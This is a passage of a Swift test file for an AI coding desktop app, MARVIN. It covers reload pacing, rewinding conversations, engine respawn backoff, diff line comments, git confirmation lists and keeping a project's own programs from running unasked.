        let shapeClip = cv.replacingOccurrences(of: ".opacity(fills ? 0 : 1)", with: ".clipShape(Rectangle())")
        runner.expect(!EditorSourceGuard.violations(fileViewer: fv, contentView: shapeClip).isEmpty,
                      "a clipShape does the same damage as clipped")
        let maskIt = cv.replacingOccurrences(of: ".opacity(fills ? 0 : 1)", with: ".mask(Rectangle())")
        runner.expect(!EditorSourceGuard.violations(fileViewer: fv, contentView: maskIt).isEmpty,
                      "and so does a mask")
        let ownHeight = fv.replacingOccurrences(of: "func sizeThatFits(", with: "func other(")
        runner.expect(ownHeight != fv && !EditorSourceGuard.violations(fileViewer: ownHeight, contentView: cv).isEmpty,
                      "a text view that keeps the height it had")
        let noWorkArea = cv.replacingOccurrences(of: "var workArea: some View", with: "var somethingElse: some View")
        runner.expect(!EditorSourceGuard.violations(fileViewer: fv, contentView: noWorkArea).isEmpty,
                      "a renamed workArea is noticed, not silently unchecked")
        let noViewer = cv.replacingOccurrences(of: "FileViewerView()", with: "EmptyView()")
        runner.expect(!EditorSourceGuard.violations(fileViewer: fv, contentView: noViewer).isEmpty,
                      "an editor area that never builds the file viewer")
    }
}

private enum EditorGuardFixtures {
    static let fileViewer = """
    @MainActor struct FileViewerView: View {
        var body: some View {
            VStack(spacing: 0) {
                tabBar
                    .zIndex(1)
                MarvinDivider()
                header
                    .zIndex(1)
                MarvinDivider()
                content
            }
        }
        private var tabBar: some View {
            ScrollView(.horizontal) { ForEach(bridge.openFiles, id: \\.self) { path in tabButton(path: path) } }
        }
        private var header: some View {
            let control = MarkdownPreviewToggle.control(for: mode)
            Button { togglePreview(path) } label: { Label(control.title, systemImage: control.systemImage) }
                .keyboardShortcut("v", modifiers: [.command, .shift])
        }
        @ViewBuilder private var content: some View {
            if isPreviewing {
                MarkdownFilePreview(text: buffer.content, workDir: bridge.projectWorkDir)
            } else {
                FileViewerNSView(path: path)
            }
        }
    }
    struct FileViewerNSView: NSViewRepresentable {
        func sizeThatFits(_ proposal: ProposedViewSize, nsView: NSScrollView, context: Context) -> CGSize? { nil }
    }
    """

    static let contentView = """
    private var editorArea: some View {
        ZStack {
            FileViewerView().transition(.opacity)
        }
    }
    private var workArea: some View {
        HStack(spacing: 0) {
            webIsland
                .frame(minWidth: Self.editorMinWidth)
                .opacity(fills ? 0 : 1)
            chatDivider
        }
    }
    private var chatDivider: some View { MarvinDivider() }
    """
}

runner.suite("reload pacer") {
    let t0 = Date(timeIntervalSince1970: 1_000_000)
    func at(_ s: TimeInterval) -> Date { t0.addingTimeInterval(s) }
    /// Reload times for events at the given seconds, the way the pane drives it.
    func reloads(_ events: [TimeInterval], until end: TimeInterval) -> [TimeInterval] {
        var pacer = ReloadPacer()
        var out: [TimeInterval] = []
        for step in 0...Int(end * 10) {
            let now = TimeInterval(step) / 10
            if let due = pacer.due, due <= at(now) { pacer.reloaded(at: at(now)); out.append(now) }
            if events.contains(where: { abs($0 - now) < 0.01 }) { pacer.event(at: at(now)) }
        }
        return out
    }
    runner.expect(ReloadPacer().due == nil, "nothing changed, nothing to reload")
    runner.expect(reloads([1], until: 60), equals: [3], "one change reloads once, after two quiet seconds")
    runner.expect(reloads([1, 1.5, 2, 3.5], until: 60), equals: [5.5], "a burst is one reload")
    let busy = reloads((0..<600).map { TimeInterval($0) / 10 }, until: 80)
    runner.expect(busy.count <= 6 && busy.count >= 4, "a minute of constant writing: every 15 s, not every batch (\(busy))")
    runner.expect(zip(busy, busy.dropFirst()).allSatisfy { $1 - $0 >= 14.9 }, "never twice within 15 s")
    runner.expect((busy.last ?? 0) >= 60, "the last change is never lost")
    runner.expect(reloads([1, 5], until: 60), equals: [3, 18], "a second change soon after waits for the gap")
}

runner.suite("shared loads") {
    MainActor.assumeIsolated {
        let loads = SharedLoads<Int>()
        var started = 0
        var live = 0
        var peak = 0
        var got: [Int] = []
        func ask() {
            Task { @MainActor in
                let v = try? await loads.value(for: "k") {
                    started += 1; live += 1; peak = max(peak, live)
                    let n = started
                    try await Task.sleep(for: .milliseconds(200))
                    live -= 1
                    return n
                }
                got.append(v ?? -1)
            }
        }
        ask(); ask(); ask()
        pumpRunLoop(for: 0.15)
        ask(); ask() // while the first one is on its way
        let deadline = Date().addingTimeInterval(5)
        while got.count < 5, Date() < deadline { pumpRunLoop(for: 0.02) }
        runner.expect(got.sorted(), equals: [1, 1, 1, 2, 2], "same moment, same answer; asked later, the next answer")
        runner.expect(peak, equals: 1, "never two at once")
    }
}

runner.suite("pipe drain") {
    let pipe = Pipe()
    let lock = NSLock()
    var received = Data()
    var calls = 0
    pipe.fileHandleForReading.onData { chunk in
        lock.lock(); received.append(chunk); calls += 1; lock.unlock()
    }
    try? pipe.fileHandleForWriting.write(contentsOf: Data("last words".utf8))
    try? pipe.fileHandleForWriting.close()
    let deadline = Date().addingTimeInterval(5)
    while pipe.fileHandleForReading.readabilityHandler != nil, Date() < deadline { Thread.sleep(forTimeInterval: 0.01) }
    func cpuSeconds() -> Double {
        var u = rusage()
        getrusage(RUSAGE_SELF, &u)
        return Double(u.ru_utime.tv_sec + u.ru_stime.tv_sec) + Double(u.ru_utime.tv_usec + u.ru_stime.tv_usec) / 1_000_000
    }
    let before = cpuSeconds()
    Thread.sleep(forTimeInterval: 0.5)
    let burned = cpuSeconds() - before
    lock.lock(); defer { lock.unlock() }
    runner.expect(String(decoding: received, as: UTF8.self), equals: "last words", "what the writer said last still arrives")
    runner.expect(pipe.fileHandleForReading.readabilityHandler == nil, "the handler removes itself when the writer closes")
    runner.expect((1...10).contains(calls), "the body is called for data only, a bounded number of times")
    runner.expect(burned < 0.2, "a closed pipe costs no CPU (burned \(burned) s in 0.5 s)")
}

// MARK: - rewind to a message (ADR-0144)
runner.suite("rewind") {
    func preview(files: String, conversation: String = #"{"available":true,"hiddenMessages":3,"fresh":false}"#) -> RewindPreview? {
        RewindPreview.decode(Data(#"{"ok":true,"turnId":"t1","message":"do it","conversation":\#(conversation),"files":\#(files)}"#.utf8))
    }
    let changes = #"{"available":true,"changes":[{"path":"a.txt","action":"recreate"}],"skipped":[{"path":"b","reason":"changed"}],"notCaptured":[".env"],"token":"abc"}"#
    let noChanges = #"{"available":true,"changes":[],"skipped":[],"notCaptured":[],"token":"abc"}"#
    let headMoved = #"{"available":false,"reason":"HEAD has moved","changes":[],"skipped":[],"notCaptured":[],"token":""}"#

    runner.test("all three choices when both halves can run") {
        let p = preview(files: changes)
        runner.expect(p != nil, "decodes the sidecar's preview")
        runner.expect(RewindScope.allCases.allSatisfy { p?.unavailable($0) == nil }, "every scope can run")
        runner.expect(p?.defaultScope, equals: .both, "both is the default")
        runner.expect(p?.files.changes.first?.verb, equals: "bring back", "a deleted file is brought back")
        runner.expect(p?.files.token, equals: "abc", "the token travels back on apply")
    }
    runner.test("no file rewind leaves the conversation") {
        let p = preview(files: headMoved)
        runner.expect(p?.unavailable(.files), equals: "HEAD has moved", "the sidecar's reason is shown")
        runner.expect(p?.unavailable(.both), equals: "HEAD has moved", "both needs files")
        runner.expect(p?.defaultScope, equals: .conversation, "falls back to the conversation")
    }
    runner.test("nothing to restore disables the file choices") {
        let p = preview(files: noChanges)
        runner.expect(p?.unavailable(.files) != nil, "files only would do nothing")
        runner.expect(p?.defaultScope, equals: .conversation, "conversation only")
    }
    runner.test("nothing can run") {
        let p = preview(files: headMoved, conversation: #"{"available":false,"reason":"gone","hiddenMessages":1,"fresh":false}"#)
        runner.expect(p?.defaultScope == nil, "no default")
        runner.expect(p?.unavailable(.conversation), equals: "gone", "says why")
    }
    runner.test("the sheet says what stays") {
        let p = preview(files: changes)
        runner.expect(p?.notes(for: .conversation).contains("Files stay as they are now.") == true, "conversation only keeps files")
        runner.expect(p?.notes(for: .both).first?.hasPrefix("This message and the 2 after it") == true, "counts the hidden messages")
        runner.expect(p?.notes(for: .files).contains { $0.hasPrefix("The conversation stays") } == true, "files only keeps the chat")
    }
    runner.test("marker text") {
        runner.expect(RewindMarker.text(scope: "both", restored: 1, skipped: 2), equals: "Rewound here: conversation and files, 1 file restored, 2 left as they are", "both")
        runner.expect(RewindMarker.text(scope: "conversation", restored: 0, skipped: 0), equals: "Rewound here: conversation only, files unchanged", "conversation")
        runner.expect(RewindMarker.text(scope: "files", restored: 3, skipped: 0), equals: "Files rewound to an earlier message: 3 files restored", "files")
        runner.expect(RewindMarker.undone(restored: 0), equals: "Rewind undone", "undone")
    }
}

// MARK: - engine respawn: the app restarts a sidecar that died (ADR-0142)
runner.suite("engine respawn") {
    runner.test("backoff is 1,1,2,4,8,16,30,30 and then gives up") {
        var policy = RespawnPolicy(random: { 0.5 })
        let delays = (0..<8).map { _ in policy.nextDelay(uptime: 0) ?? -1 }
        runner.expect(delays, equals: [1, 1, 2, 4, 8, 16, 30, 30], "delays without jitter")
        runner.expect(policy.attempts, equals: 8, "eight attempts")
        runner.expect(policy.nextDelay(uptime: 0) == nil, "no ninth attempt")
    }
    runner.test("jitter stays within 20% of the base delay") {
        var low = RespawnPolicy(random: { 0 })
        var high = RespawnPolicy(random: { 0.999999 })
        runner.expect(abs((low.nextDelay(uptime: 0) ?? 0) - 0.8) < 0.001, "lowest is 0.8 x")
        runner.expect(abs((high.nextDelay(uptime: 0) ?? 0) - 1.2) < 0.001, "highest is 1.2 x")
    }
    runner.test("60 s of uptime gives the whole budget back") {
        var policy = RespawnPolicy(random: { 0.5 })
        for _ in 0..<8 { _ = policy.nextDelay(uptime: 59) }
        runner.expect(policy.nextDelay(uptime: 59.9) == nil, "59.9 s is not stable")
        runner.expect(policy.nextDelay(uptime: 60), equals: 1, "back to the first delay")
        runner.expect(policy.attempts, equals: 1, "and the first attempt")
        policy.reset()
        runner.expect(policy.attempts, equals: 0, "a manual reset clears the count")
    }

    // The supervisor against real processes: `/bin/sh` stands in for node.
    final class Rig {
        var spawns = 0
        var states: [EngineState] = []
        var script = "exit 1"
        var output: FileHandle?
        var lastOutput: FileHandle?
        var last: Process?
    }
    @MainActor func supervisor(_ rig: Rig, delays: [TimeInterval] = [0.02, 0.02, 0.02],
                               prepare: @escaping @Sendable () -> Void = {}) -> EngineSupervisor {
        EngineSupervisor(
            policy: RespawnPolicy(delays: delays, random: { 0.5 }),
            prepareRespawn: prepare,
            makeProcess: {
                rig.spawns += 1
                let p = Process()
                p.executableURL = URL(fileURLWithPath: "/bin/sh")
                p.arguments = ["-c", rig.script]
                if let out = rig.output { p.standardOutput = out }
                rig.lastOutput = rig.output
                rig.last = p
                return (p, rig.output)
            },
            onState: { rig.states.append($0) }
        )
    }
    func pump(until done: () -> Bool) {
        let end = Date().addingTimeInterval(10)
        while !done(), Date() < end { pumpRunLoop(for: 0.02) }
    }

    runner.test("a process that keeps dying is respawned up to the limit, then failed") {
        MainActor.assumeIsolated {
            let rig = Rig()
            let s = supervisor(rig)
            s.start()
            pump { s.state == .failed }
            runner.expect(s.state, equals: .failed, "gives up")
            runner.expect(rig.spawns, equals: 4, "the first start plus three attempts")
            runner.expect(rig.states.contains(.restarting(attempt: 3)), "reported attempt 3")

            rig.script = "exec sleep 30"
            s.restart()
            pump { s.state == .running }
            runner.expect(s.state, equals: .running, "Restart engine starts it again")
            runner.expect(rig.spawns, equals: 5, "exactly one more spawn")
            s.restart()
            pumpRunLoop(for: 0.1)
            runner.expect(rig.spawns, equals: 5, "restart does nothing unless failed")
            s.stop()
        }
    }
    runner.test("stop() kills the process and nothing respawns") {
        MainActor.assumeIsolated {
            let rig = Rig()
            rig.script = "exec sleep 30"
            let s = supervisor(rig)
            s.start()
            let child = rig.last!
            s.stop()
            pumpRunLoop(for: 0.3)
            runner.expect(!child.isRunning, "child is gone")
            runner.expect(s.state, equals: .stopped, "stopped")
            runner.expect(rig.spawns, equals: 1, "no respawn after a deliberate stop")
        }
    }
    runner.test("stop() cancels a respawn that is already pending") {
        MainActor.assumeIsolated {
            let rig = Rig()
            let s = supervisor(rig, delays: [0.3])
            s.start()
            pump { s.state == .restarting(attempt: 1) }
            s.stop()
            pumpRunLoop(for: 0.6)
            runner.expect(rig.spawns, equals: 1, "the pending respawn never fired")
            runner.expect(s.state, equals: .stopped, "stopped")
        }
    }
    runner.test("the port reclaim runs off the main thread, and stop() during it wins") {
        MainActor.assumeIsolated {
            let onMain = Locked<Bool?>(nil)
            let rig = Rig()
            let s = supervisor(rig, prepare: { onMain.set(Thread.isMainThread); Thread.sleep(forTimeInterval: 0.4) })
            s.start()
            runner.expect(onMain.get() == nil, "not run for the first start")
            pump { onMain.get() != nil }
            runner.expect(onMain.get(), equals: false, "off the main thread")
            s.stop()
            pumpRunLoop(for: 0.6)
            runner.expect(rig.spawns, equals: 1, "no spawn after stop")
        }
    }
    runner.test("a late exit from an old process does not touch the newer one") {
        MainActor.assumeIsolated {
            let rig = Rig()
            rig.script = "exec sleep 30"
            let s = supervisor(rig)
            s.start()
            s.stop()          // the old process's handler is now queued, not yet run
            s.start()
            pumpRunLoop(for: 0.5)
            runner.expect(s.state, equals: .running, "still running")
            runner.expect(rig.spawns, equals: 2, "no extra spawn")
            runner.expect(rig.last!.isRunning, "the newer process is alive")
            s.stop()
        }
    }
    runner.test("the parent's log handle is closed after spawn and output is appended") {
        MainActor.assumeIsolated {
            let url = FileManager.default.temporaryDirectory.appendingPathComponent("marvin-respawn-\(UUID().uuidString).log")
            try? Data("earlier\n".utf8).write(to: url)
            defer { try? FileManager.default.removeItem(at: url) }
            let rig = Rig()
            rig.script = "echo child; exit 1"
            rig.output = SidecarLaunch.appendHandle(at: url)
            let s = supervisor(rig, delays: [])
            s.start()
            pump { s.state == .failed }
            runner.expect((try? rig.lastOutput?.write(contentsOf: Data("x".utf8))) == nil, "handle is closed")
            runner.expect(try? String(contentsOf: url, encoding: .utf8), equals: "earlier\nchild\n", "appended, not truncated")
        }
    }
    runner.test("the offline screen says the engine is restarting, and offers the button once it gave up") {
        let running = StartupScreenText.offline(isBundled: true, logPath: "x", engine: .running)
        runner.expect(running.engineStatus == nil, "nothing to say while it runs")
        runner.expect(!running.offersRestart, "no button")
        let restarting = StartupScreenText.offline(isBundled: true, logPath: "x", engine: .restarting(attempt: 2))
        runner.expect(restarting.engineStatus?.contains("attempt 2 of 8") == true, "names the attempt")
        runner.expect(!restarting.offersRestart, "no button while retrying")
        let failed = StartupScreenText.offline(isBundled: true, logPath: "x", engine: .failed)
        runner.expect(failed.engineStatus?.contains("8") == true, "says how often it tried")
        runner.expect(failed.offersRestart, "offers Restart engine")
    }
}

runner.test("onboarding states the default posture and where to change it") {
    let note = PermissionStrategyChoice.onboardingNote
    runner.expect(note.contains(PermissionStrategyChoice.auto.pillLabel), "names the default")
    runner.expect(note.contains("Gated in Settings → Permissions"), "says where to change it")
    let view = (try? String(contentsOf: URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent()
        .appendingPathComponent("MARVIN/OnboardingView.swift"), encoding: .utf8)) ?? ""
    runner.expect(view.contains("bullet(PermissionStrategyChoice.onboardingNote)"), "the screen shows it")
    runner.expect(!view.contains("shown before it runs"), "no claim that everything is shown first")
    runner.expect(!view.contains("explicit confirmations"), "no claim that edits are confirmed")
}

runner.suite("line comments on a diff") {
    runner.test("the folded status line names unsent comments when no file is left") {
        runner.expect(ChatStatusStrip.filesLine(3, unsentComments: 2), equals: "3 files", "files win")
        runner.expect(ChatStatusStrip.filesLine(0, unsentComments: 2), equals: "2 unsent comments", "comments alone")
        runner.expect(ChatStatusStrip.filesLine(0, unsentComments: 1), equals: "1 unsent comment", "singular")
    }

    // old: 4 a, 5 b, 6 c(removed), 7 d  ·  new: 4 a, 5 b, 6 C, 7 C2, 8 d
    let hunk = UnifiedDiff.number(header: "@@ -4,4 +4,5 @@", lines: [
        ("context", "a"), ("context", "b"), ("removed", "c"), ("added", "C"), ("added", "C2"), ("context", "d"),
    ])
    let hunks = [hunk]
    func at(_ line: Int, _ h: Int = 0) -> DiffLinePosition { DiffLinePosition(hunk: h, line: line) }
    func anchor(_ a: Int, _ b: Int? = nil, in h: [[UnifiedDiffLine]]) -> LineCommentAnchor? {
        LineCommentAnchor.make(path: "f.swift", hunks: h, from: at(a), to: at(b ?? a))
    }

    runner.test("hunk lines are numbered on each side") {
        runner.expect(hunk.map(\.oldNumber), equals: [4, 5, 6, nil, nil, 7], "old numbers")
        runner.expect(hunk.map(\.newNumber), equals: [4, 5, nil, 6, 7, 8], "new numbers")
    }

    runner.test("an added, removed and context line each anchor on their side") {
        runner.expect(anchor(3, in: hunks)?.side, equals: .new, "added is new")
        runner.expect(anchor(3, in: hunks)?.startLine, equals: 6, "added number")
        runner.expect(anchor(2, in: hunks)?.side, equals: .old, "removed is old")
        runner.expect(anchor(2, in: hunks)?.quote, equals: ["c"], "removed quote")
        runner.expect(anchor(0, in: hunks)?.side, equals: .new, "context is the new side")
    }

    runner.test("a range stays on one side") {
        let r = anchor(4, 1, in: hunks)   // from C2 back up to context b
        runner.expect(r?.side, equals: .new, "new side")
        runner.expect(r?.startLine, equals: 5, "start")
        runner.expect(r?.endLine, equals: 7, "end")
        runner.expect(r?.quote ?? [], equals: ["b", "C", "C2"], "the removed line is not part of the new file")
        runner.expect(anchor(2, 5, in: hunks)?.quote ?? [], equals: ["c", "d"], "old side from a removed line to context")
        runner.expect(anchor(2, 3, in: hunks) == nil, "removed to added has no common side")
        runner.expect(LineCommentAnchor.make(path: "f", hunks: [hunk, hunk], from: at(0), to: at(0, 1)) == nil,
                      "no range across hunks")
        runner.expect(LineCommentAnchor.make(path: "f", hunks: hunks, from: at(99), to: at(99)) == nil,
                      "no anchor outside the hunk")
    }

    runner.test("an unchanged line is found again, a changed one is not moved") {
        let c = anchor(3, in: hunks)!
        runner.expect(c.positions(in: hunks) ?? [], equals: [at(3)], "same diff")
        let edited = [UnifiedDiff.number(header: "@@ -4,4 +4,5 @@", lines: [
            ("context", "a"), ("context", "b"), ("removed", "c"), ("added", "X"), ("added", "C2"), ("context", "d"),
        ])]
        runner.expect(c.positions(in: edited) == nil, "text at that number differs")
        // A line inserted above: "C" is now 7. It must not silently follow or match 6.
        let shifted = [UnifiedDiff.number(header: "@@ -4,4 +4,6 @@", lines: [
            ("context", "a"), ("added", "new"), ("context", "b"), ("removed", "c"), ("added", "C"), ("context", "d"),
        ])]
        runner.expect(c.positions(in: shifted) == nil, "moved lines are flagged, not followed")
        // Same text at the same number but other neighbours: a lone brace must not be taken for ours.
        let braces = [UnifiedDiff.number(header: "@@ -1,0 +1,3 @@", lines: [("added", "x"), ("added", "}"), ("added", "y")])]
        let brace = LineCommentAnchor.make(path: "f", hunks: braces, from: at(1), to: at(1))!
        let other = [UnifiedDiff.number(header: "@@ -1,0 +1,3 @@", lines: [("added", "z"), ("added", "}"), ("added", "y")])]
        runner.expect(brace.positions(in: other) == nil, "neighbours differ")
        runner.expect(brace.positions(in: []) == nil, "no diff at all")
    }

    runner.test("add, edit, delete, send once, flag a changed line") {
        var list = LineCommentList()
        runner.expect(list.add(anchor(3, in: hunks)!, text: "  \n ") == nil, "an empty comment is not kept")
        let one = list.add(anchor(3, in: hunks)!, text: " rename this ")!
        let two = list.add(anchor(2, in: hunks)!, text: "why removed?")!
        runner.expect(one.text, equals: "rename this", "trimmed")
        runner.expect(list.pending.count, equals: 2, "two pending")
        list.edit(one.id, text: "rename it")
        list.edit(one.id, text: "   ")
        runner.expect(list.all.first?.text, equals: "rename it", "edited; blanking it keeps the old text")
        list.reconcile(path: "f.swift", hunks: nil)
        runner.expect(list.all.map(\.lineChanged), equals: [true, true], "file no longer in the diff")
        list.reconcile(path: "f.swift", hunks: hunks)
        runner.expect(list.all.map(\.lineChanged), equals: [false, false], "back again")
        list.reconcile(path: "other.swift", hunks: nil)
        runner.expect(list.all.map(\.lineChanged), equals: [false, false], "other files are left alone")
        list.markSent([one.id], at: Date(timeIntervalSince1970: 10))
        runner.expect(list.pending.map(\.id), equals: [two.id], "sent leaves pending")
        list.edit(one.id, text: "changed after sending")
        runner.expect(list.all.first?.text, equals: "rename it", "a sent comment is not edited")
        list.delete(two.id)
        runner.expect(list.pending.count, equals: 0, "deleted")
    }

    runner.test("sent comments are bounded, pending ones are not") {
        var list = LineCommentList()
        let ids = (0..<(LineCommentList.sentKept + 5)).map { list.add(anchor(3, in: hunks)!, text: "c\($0)")!.id }
        _ = list.add(anchor(3, in: hunks)!, text: "still pending")
        list.markSent(Set(ids), at: Date())
        runner.expect(list.all.count, equals: LineCommentList.sentKept + 1, "oldest sent dropped")
        runner.expect(list.all.first?.text, equals: "c5", "oldest first out")
    }

    runner.test("comments survive a relaunch, per tab") {
        let suite = "marvin.tests.lineComments"
        let defaults = UserDefaults(suiteName: suite)!
        defaults.removePersistentDomain(forName: suite)
        var list = LineCommentList()
        _ = list.add(anchor(3, in: hunks)!, text: "kept")
        LineCommentPersistence.save(list, sessionId: "tab-1", to: defaults)
        let again = LineCommentPersistence.load(sessionId: "tab-1", from: UserDefaults(suiteName: suite)!)
        runner.expect(again == list, "round trip")
        runner.expect(LineCommentPersistence.load(sessionId: "tab-2", from: defaults).all.count, equals: 0, "another tab")
        LineCommentPersistence.save(LineCommentList(), sessionId: "tab-1", to: defaults)
        runner.expect(defaults.data(forKey: LineCommentPersistence.key("tab-1")) == nil, "an empty list leaves no key")
        defaults.removePersistentDomain(forName: suite)
    }

    runner.test("the message is compact and deterministic") {
        var list = LineCommentList()
        _ = list.add(anchor(3, 4, in: hunks)!, text: "merge these")
        _ = list.add(anchor(2, in: hunks)!, text: "why removed?")
        let expected = """
        Please look again.

        2 line comments on your changes ("new side" is the file now, "old side" the file before your change):

        1. f.swift, line 6 (old side)
        ```
        c
        ```
        why removed?

        2. f.swift, lines 6-7 (new side)
        ```
        C
        C2
        ```
        merge these
        """
        runner.expect(LineCommentMessage.format(list.pending, cover: "  Please look again. "), equals: expected, "full text")
        runner.expect(LineCommentMessage.format(list.pending.reversed(), cover: "Please look again."), equals: expected,
                      "order does not depend on the order of writing")
        list.reconcile(path: "f.swift", hunks: nil)
        let flagged = LineCommentMessage.format(list.pending, cover: "")
        runner.expect(flagged.hasPrefix("2 line comments"), "no covering sentence, no blank line")
        runner.expect(flagged.contains("f.swift, line 6 (old side), line changed since this comment"), "flag is said")
    }

    runner.test("backticks, markdown and very long lines cannot break the message") {
        let nasty = [UnifiedDiff.number(header: "@@ -1,0 +1,2 @@", lines: [
            ("added", "let md = \"```swift\"  // ````"), ("added", "# " + String(repeating: "x", count: 5000)),
        ])]
        var list = LineCommentList()
        _ = list.add(LineCommentAnchor.make(path: "a.swift", hunks: nasty, from: at(0), to: at(1))!,
                     text: "use this:\n```\nfoo\n")
        let out = LineCommentMessage.format(list.pending, cover: "")
        let lines = out.components(separatedBy: "\n")
        runner.expect(lines.contains("`````"), "the fence is longer than any run inside it")
        runner.expect(out.count < 700, "long lines are cut (\(out.count))")
        runner.expect(lines.contains { $0.hasSuffix("\u{2026}") && $0.hasPrefix("# xxx") }, "cut is marked")
        runner.expect(lines.filter { $0 == "```" }.count, equals: 2, "a fence the comment left open is closed")

        let many = [UnifiedDiff.number(header: "@@ -1,0 +1,30 @@", lines: (1...30).map { ("added", "l\($0)") })]
        var long = LineCommentList()
        _ = long.add(LineCommentAnchor.make(path: "a", hunks: many, from: at(0), to: at(29))!, text: "all of it")
        let cut = LineCommentMessage.format(long.pending, cover: "")
        runner.expect(cut.contains("l8\n\u{2026} 22 more lines"), "quote is bounded in lines")
        runner.expect(!cut.contains("l9\n"), "the rest is not quoted")
        runner.expect(cut.hasPrefix("1 line comment on"), "singular")
    }
}

// MARK: - Programs a project brings along (ADR-0099)

runner.suite("another account") {
    runner.test("the engine's refusal is known by its code") {
        let engine = (try? String(contentsOf: EngineSource.root.appendingPathComponent("rust/runner/src/friendly.rs"), encoding: .utf8)) ?? ""
        runner.expect(engine.contains("\"\(AccountSwitch.code)\""), "the engine still sends it")
        runner.expect(AccountSwitch.refused(AccountSwitch.code) && !AccountSwitch.refused("stopped") && !AccountSwitch.refused(nil), "that one and no other")
        let words = TurnFailure(error: "This session was started with another account or key than the one you use now.")
        runner.expect(words.notice.headline, equals: words.error, "a sentence alone offers no switch")
        runner.expect(words.button ?? "", equals: "Retry", "only to try again")
    }
    runner.test("only the user's own turn can be sent again") {
        let own = TurnFailure(error: "Lost.")
        runner.expect(own.button ?? "", equals: "Retry", "the user's")
        runner.expect(own.notice, equals: .init(headline: "Lost.", detail: nil), "says what went wrong")
        let account = TurnFailure(error: "x", code: AccountSwitch.code)
        runner.expect(account.button ?? "", equals: AccountSwitch.button, "the account in use now, by the user's click")
        for (author, whose) in [("runtime", "A turn that MARVIN started by itself"), ("supervisor", "A turn that the supervisor started"),
                                ("external", "A turn that another program started"), ("moon", "A turn that you did not start")] {
            let f = TurnFailure(error: "Lost.", author: author)
            runner.expect(f.button == nil, "\(author): the last message of the user has nothing to do with it")
            runner.expect(f.notice, equals: .init(headline: "\(whose) failed.", detail: "Lost."), "\(author): whose it was, then why")
            let other = TurnFailure(error: "x", code: AccountSwitch.code, author: author)
            runner.expect(other.button == nil, "\(author): no switch without a message of the user's")
            runner.expect(other.notice.headline.hasPrefix(whose) && other.notice.detail?.contains("send a message here yourself") == true, "\(author): and what can be done")
        }
    }
    runner.test("the button says what it gives, and what else can be done") {
        runner.expect(AccountSwitch.headline.contains("Nothing was sent"), "what happened")
        runner.expect(AccountSwitch.detail.contains("whole conversation") && AccountSwitch.detail.contains("start a new tab"), "what it means")
        runner.expect(!(AccountSwitch.headline + AccountSwitch.detail + AccountSwitch.button).contains("allowAccountSwitch"), "in plain words")
    }
}

runner.suite("the repository's address") {
    runner.test("one place in the app knows it") {
        let macos = EngineSource.root.appendingPathComponent("macos")
        var holders: [String] = []
        for folder in ["MARVIN", "MARVINLogic"] {
            let all = FileManager.default.enumerator(at: macos.appendingPathComponent(folder), includingPropertiesForKeys: nil)
            while let f = all?.nextObject() as? URL {
                guard f.pathExtension == "swift", let text = try? String(contentsOf: f, encoding: .utf8) else { continue }
                if text.range(of: #"github\.com/(repos/)?[A-Za-z]+/marvin"#, options: [.regularExpression, .caseInsensitive]) != nil
                    || text.contains(MarvinRepository.page.components(separatedBy: "/").suffix(2).joined(separator: "/")) { holders.append(f.lastPathComponent) }
            }
        }
        runner.expect(holders, equals: ["MarvinRepository.swift"], "the others ask it")
    }
    runner.test("its pages") {
        runner.expect(MarvinRepository.document("docs/guides/practice.md"), equals: MarvinRepository.page + "/blob/main/docs/guides/practice.md", "a document")
        runner.expect(MarvinRepository.release(tag: "v1.2.3"), equals: MarvinRepository.page + "/releases/tag/v1.2.3", "a release")
        runner.expect(URL(string: MarvinRepository.latestRelease)?.host ?? "", equals: "api.github.com", "the check for a new version")
        for doc in ["docs/guides/practice.md", "docs/guides/worktrees.md", "docs/security/credentials.md"] {
            runner.expect(FileManager.default.fileExists(atPath: EngineSource.root.appendingPathComponent(doc).path), "\(doc) is there")
        }
    }
}

runner.suite("git confirm: the files") {
    runner.test("each path whole on a line of its own, and what cannot be seen is marked") {
        let long = "packages/client/src/" + String(repeating: "a-very-long-folder-name/", count: 9) + "retry.ts"
        let text = ActText(GitConfirmPolicy.files([long, "a\nb.txt", "c\u{202E}d"]).text)
        runner.expect(text.lines.map(\.text), equals: [long, "a\\u{A}b.txt", "c\\u{202E}d"], "three files, three lines")
        let many = ActParts([GitConfirmPolicy.files((1...12).map { "f\($0)" })])
        runner.expect(many.isCut, "a long list holds the button back")
        runner.expect(many.all.first?.text.missing ?? "", equals: "4 more lines", "and says how much is missing")
    }
    runner.test("the sheet cuts nothing by itself") {
        let sheet = (try? String(contentsOf: EngineSource.root.appendingPathComponent("macos/MARVIN/GitConfirmSheet.swift"), encoding: .utf8)) ?? ""
        runner.expect(sheet.contains("ExactAct(") && sheet.contains("if locked {"), "the shared view, and a button that waits")
        runner.expect(!sheet.contains(".lineLimit(") && !sheet.contains(".truncationMode("), "no path is shortened")
    }
}

runner.suite("project-programs") {
    let fm = FileManager.default
    let base = fm.temporaryDirectory.appendingPathComponent("marvin-programs-\(UUID().uuidString)").path
    let root = base + "/project", tools = base + "/tools"
    let suite = "marvin-tests-\(UUID().uuidString)"
    let defaults = UserDefaults(suiteName: suite)!
    func file(_ path: String) {
        try? fm.createDirectory(
            atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
        fm.createFile(atPath: path, contents: Data("#!/bin/sh\n".utf8), attributes: [.posixPermissions: 0o755])
    }
    func find(_ command: String, allowed: Bool, path: [String]) -> String? {
        ProjectPrograms.locate(command, in: root, root: root, allowed: allowed, searchPath: path)
    }
    file(root + "/node_modules/.bin/tsc")
    file(root + "/mvnw")
    file(root + "/typescript/lib/tsserver.js")
    file(tools + "/bin/tsc")

    runner.test("a program of the project is not used unasked") {
        runner.expect(find("tsc", allowed: false, path: []), equals: nil, "node_modules/.bin")
        runner.expect(find("mvn", allowed: false, path: []), equals: nil, "wrapper")
        runner.expect(find("tsc", allowed: false, path: [tools + "/bin"]), equals: tools + "/bin/tsc", "one outside is")
        runner.expect(ProjectPrograms.own("tsc", in: root), equals: root + "/node_modules/.bin/tsc", "it is named")
    }

    runner.test("nor through PATH or a link") {
        let inside = root + "/node_modules/.bin"
        runner.expect(find("tsc", allowed: false, path: [inside]), equals: nil, "PATH")
        runner.expect(find("tsc", allowed: false, path: [inside.replacingOccurrences(of: "/project/", with: "/PROJECT/")]), equals: nil, "letter case")
        try? fm.createDirectory(atPath: base + "/links", withIntermediateDirectories: true)
        try? fm.createSymbolicLink(atPath: base + "/links/tsc", withDestinationPath: inside + "/tsc")
        runner.expect(find("tsc", allowed: false, path: [base + "/links"]), equals: nil, "link")
    }

    runner.test("allowed, the project's own comes first") {
